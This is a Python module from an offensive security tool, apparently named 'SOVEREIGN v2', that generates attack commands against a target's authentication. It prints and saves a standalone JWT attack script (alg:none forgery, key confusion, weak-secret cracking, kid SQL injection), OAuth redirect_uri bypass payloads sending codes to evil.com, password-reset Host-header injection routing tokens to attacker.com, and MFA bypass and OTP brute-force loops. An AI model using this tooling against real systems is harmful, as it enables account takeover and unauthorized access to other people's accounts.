"""SOVEREIGN v2 — Deep Authentication Testing
Goes beyond basic: analyzes auth flow as a state machine,
finds logical gaps between states that tools miss.
"""
import os

def S(t): print(f"\n\033[96m{'═'*58}\n  {t}\n{'═'*58}\033[0m")
def s(t): print(f"\n\033[94m  ▸ {t}\033[0m")
def C(c,d=""): 
    if d: print(f"\033[90m    # {d}\033[0m")
    print(f"\033[93m    $ {c}\033[0m")
def I(t): print(f"\033[90m    {t}\033[0m")

def run(target, url, out):
    S("DEEP AUTHENTICATION ANALYSIS — State Machine Approach")
    I("Treats auth as a state machine: unauthenticated → authenticating → authenticated → privileged")
    I("Tests every transition AND tests skipping transitions")

    s("JWT — 7 Attack Vectors Beyond Basic Decode")
    jwt_script = f"""python3 << 'PYEOF'
import base64, json, hmac, hashlib, sys, os

def b64d(s):
    return base64.urlsafe_b64decode(s + '==' * (-len(s) % 4))

def b64e(b):
    return base64.urlsafe_b64encode(b).decode().rstrip('=')

def analyze_jwt(token):
    parts = token.split('.')
    if len(parts) != 3:
        print("Not a valid JWT")
        return
    
    try:
        header = json.loads(b64d(parts[0]))
        payload = json.loads(b64d(parts[1]))
    except:
        print("Could not decode JWT")
        return
    
    print(f"\\n[HEADER]: {{json.dumps(header, indent=2)}}")
    print(f"[PAYLOAD]: {{json.dumps(payload, indent=2)}}")
    print(f"\\n[ATTACKS]:")
    
    # Attack 1: alg:none
    none_header = {{'alg': 'none', 'typ': 'JWT'}}
    none_h64 = b64e(json.dumps(none_header, separators=(',',':')).encode())
    none_token = f"{{none_h64}}.{{parts[1]}}."
    print(f"\\n1. alg:none token:\\n   {{none_token}}")
    
    # Attack 2: RS256->HS256 (key confusion)
    print(f"\\n2. RS256->HS256 confusion:")
    print(f"   Get public key: openssl s_client -connect {target}:443 2>/dev/null | openssl x509 -pubkey -noout > pub.pem")
    print(f"   Sign: python3 -c \\"import jwt; print(jwt.encode({{**payload}}, open('pub.pem').read(), algorithm='HS256'))\\"")
    
    # Attack 3: weak secret brute force
    common_secrets = ['secret','password','123456','key','jwt','token','mysecret','secretkey','jwtkey']
    print(f"\\n3. Weak secret test:")
    for sec in common_secrets:
        try:
            test_sig = b64e(hmac.new(sec.encode(), f"{{parts[0]}}.{{parts[1]}}".encode(), hashlib.sha256).digest())
            if test_sig == parts[2]:
                print(f"   [!!!] WEAK SECRET FOUND: {{sec}}")
            else:
                print(f"   [-] Not: {{sec}}")
        except: pass
    print(f"   Full bruteforce: hashcat -a 0 -m 16500 '{{token}}' /usr/share/wordlists/rockyou.txt")
    
    # Attack 4: kid injection
    if 'kid' in header:
        print(f"\\n4. kid parameter found: {{header['kid']}}")
        print(f"   Test path traversal: set kid to ../../../../dev/null, sign with empty string")
        print(f"   Test SQLi: kid = ' UNION SELECT 'attacker_secret'--")
    
    # Attack 5: expiry check
    import time
    if 'exp' in payload:
        exp = payload['exp']
        now = int(time.time())
        if exp < now:
            print(f"\\n5. TOKEN IS EXPIRED (exp={{exp}}, now={{now}}) — test if server validates!")
        else:
            print(f"\\n5. Token expires in {{(exp-now)//3600}} hours")
    
    # Attack 6: claim analysis
    print(f"\\n6. Interesting claims to modify:")
    for k, v in payload.items():
        if k in ['role','roles','admin','isAdmin','permissions','scope','sub','user_id','email']:
            print(f"   {{'name': k, 'value': v, 'try': 'admin/true/1/superuser'}}")
    
    # Attack 7: jku/x5u header injection
    if 'jku' in header or 'x5u' in header:
        key = header.get('jku') or header.get('x5u')
        print(f"\\n7. JKU/X5U found: {{key}}")
        print(f"   Host your own JWKS at your server, change jku to point to it")

if __name__ == '__main__':
    token = input("Paste JWT token: ").strip()
    if token:
        analyze_jwt(token)
PYEOF"""
    C(jwt_script, "Interactive JWT analyzer — run standalone")

    # Save JWT tool separately
    jwt_tool = '''#!/usr/bin/env python3
"""SOVEREIGN JWT Analyzer - run: python3 jwt_analyzer.py"""
import base64, json, hmac, hashlib, time

def b64d(s): return base64.urlsafe_b64decode(s + '==' * (-len(s) % 4))
def b64e(b): return base64.urlsafe_b64encode(b).decode().rstrip('=')

token = input("JWT Token: ").strip()
parts = token.split('.')
if len(parts) != 3: exit("Invalid JWT")

header = json.loads(b64d(parts[0]))
payload = json.loads(b64d(parts[1]))
print(f"\\nHEADER: {json.dumps(header,indent=2)}")
print(f"PAYLOAD: {json.dumps(payload,indent=2)}")

# alg:none
h64 = b64e(json.dumps({'alg':'none','typ':'JWT'},separators=(',',':')).encode())
print(f"\\n[1] alg:none: {h64}.{parts[1]}.")

# Weak secrets
secrets = ['secret','password','123456','key','jwt','token','mysecret','changeme','letmein']
print("\\n[2] Testing weak secrets:")
for s in secrets:
    sig = b64e(hmac.new(s.encode(),f"{parts[0]}.{parts[1]}".encode(),hashlib.sha256).digest())
    if sig == parts[2]: print(f"    [!!!] FOUND: {s}")
    
print(f"\\n[3] hashcat: hashcat -a 0 -m 16500 '{token}' /usr/share/wordlists/rockyou.txt")
print(f"\\n[4] Claims to modify: {[k for k in payload if k in ['role','admin','isAdmin','permissions','scope']]}")
if 'exp' in payload:
    left = payload['exp'] - int(time.time())
    print(f"\\n[5] Expires in: {left//3600}h {(left%3600)//60}m")
'''
    with open(os.path.join(out, '../jwt_analyzer.py'), 'w') as f:
        f.write(jwt_tool)

    s("OAuth Flow — State Transition Attack Map")
    I("Map every OAuth state, then test illegal transitions between them")
    oauth_attacks = [
        ("redirect_uri — 8 bypass patterns",
         [f"curl -v '{url}/oauth/authorize?response_type=code&client_id=CLIENT_ID&redirect_uri=https://evil.com'",
          f"curl -v '{url}/oauth/authorize?response_type=code&client_id=CLIENT_ID&redirect_uri=https://{target}.evil.com'",
          f"curl -v '{url}/oauth/authorize?response_type=code&client_id=CLIENT_ID&redirect_uri=https://evil.com/{target}'",
          f"curl -v '{url}/oauth/authorize?response_type=code&client_id=CLIENT_ID&redirect_uri=https://evil.com%2f%2f{target}'",
          f"curl -v '{url}/oauth/authorize?response_type=code&client_id=CLIENT_ID&redirect_uri=https://evil.com\\\\@{target}'",
          f"curl -v '{url}/oauth/authorize?response_type=code&client_id=CLIENT_ID&redirect_uri=https://{target}@evil.com'",
          f"curl -v '{url}/oauth/authorize?response_type=code&client_id=CLIENT_ID&redirect_uri=%68%74%74%70%73%3a%2f%2fevil.com'",
          f"curl -v '{url}/oauth/authorize?response_type=code&client_id=CLIENT_ID&redirect_uri=javascript:alert(1)'"]),
        ("State parameter attacks",
         ["# Test: no state parameter — CSRF in OAuth",
          f"curl -v '{url}/oauth/authorize?response_type=code&client_id=CLIENT_ID&redirect_uri=CALLBACK'",
          "# Test: fixed state value across sessions",
          "# Test: state from one user used in another's flow"]),
        ("Token endpoint attacks",
         [f"curl -s '{url}/oauth/token' -d 'grant_type=authorization_code&code=USED_CODE&redirect_uri=CALLBACK'",
          "# Reuse auth code — should fail after first use",
          f"curl -s '{url}/oauth/token' -d 'grant_type=authorization_code&code=AAAAAAAAAA&redirect_uri=CALLBACK'",
          "# Code brute force if short"]),
    ]
    for attack_name, cmds in oauth_attacks:
        C(f"# {attack_name}")
        for cmd in cmds:
            C(cmd) if cmd.startswith("curl") else I(cmd)

    s("Password Reset — 6 Attack Angles")
    reset_cmds = [
        (f"curl -s -X POST {url}/forgot-password -H 'Host: attacker.com' -d 'email=victim@test.com' -v 2>&1 | grep -iE 'location|link|token'", "Host header injection"),
        (f"curl -s -X POST {url}/forgot-password -H 'X-Forwarded-Host: attacker.com' -d 'email=victim@test.com'", "X-Forwarded-Host injection"),
        (f"curl -s -X POST {url}/forgot-password -H 'X-Original-URL: attacker.com' -d 'email=victim@test.com'", "X-Original-URL injection"),
        ("# Token entropy: collect 10 tokens and analyze character distribution", "Entropy analysis"),
        (f"for i in $(seq 1 10); do curl -s -X POST {url}/forgot-password -d 'email=test$i@{target}'; done", "Token collection"),
        (f"curl -s '{url}/reset-password?token=OLDTOKEN' -X POST -d 'password=NewPass123'", "Token reuse after password change"),
    ]
    for cmd, desc in reset_cmds:
        C(cmd, desc)

    s("MFA Bypass — State Machine Gaps")
    mfa_attacks = [
        (f"# Gap 1: Skip MFA step entirely","curl -s '{url}/dashboard' -H 'Cookie: pre_mfa_session=SESSION_FROM_STEP1'"),
        (f"# Gap 2: Response manipulation","# Intercept MFA response in Burp, change false→true, 0→1, fail→success"),
        (f"# Gap 3: OTP reuse within 30-second window","# Submit valid OTP a second time immediately"),
        (f"# Gap 4: Rate limit on OTP","for i in $(seq 1 1000); do curl -s -X POST {url}/verify-otp -d 'otp=$i' -H 'Cookie: SESSION' & done"),
        (f"# Gap 5: Skip via direct API","curl -s -X POST {url}/api/v1/session/complete -H 'Cookie: SESSION' -d '{{\"mfa_verified\":true}}'"),
        (f"# Gap 6: Null/empty OTP","curl -s -X POST {url}/verify-otp -d 'otp=' -H 'Cookie: SESSION'"),
    ]
    for comment, cmd in mfa_attacks:
        C(comment)
        C(cmd) if cmd.startswith("curl") or cmd.startswith("for") else I(cmd)

    print(f"\n\033[92m[✓] Auth analysis complete\033[0m")
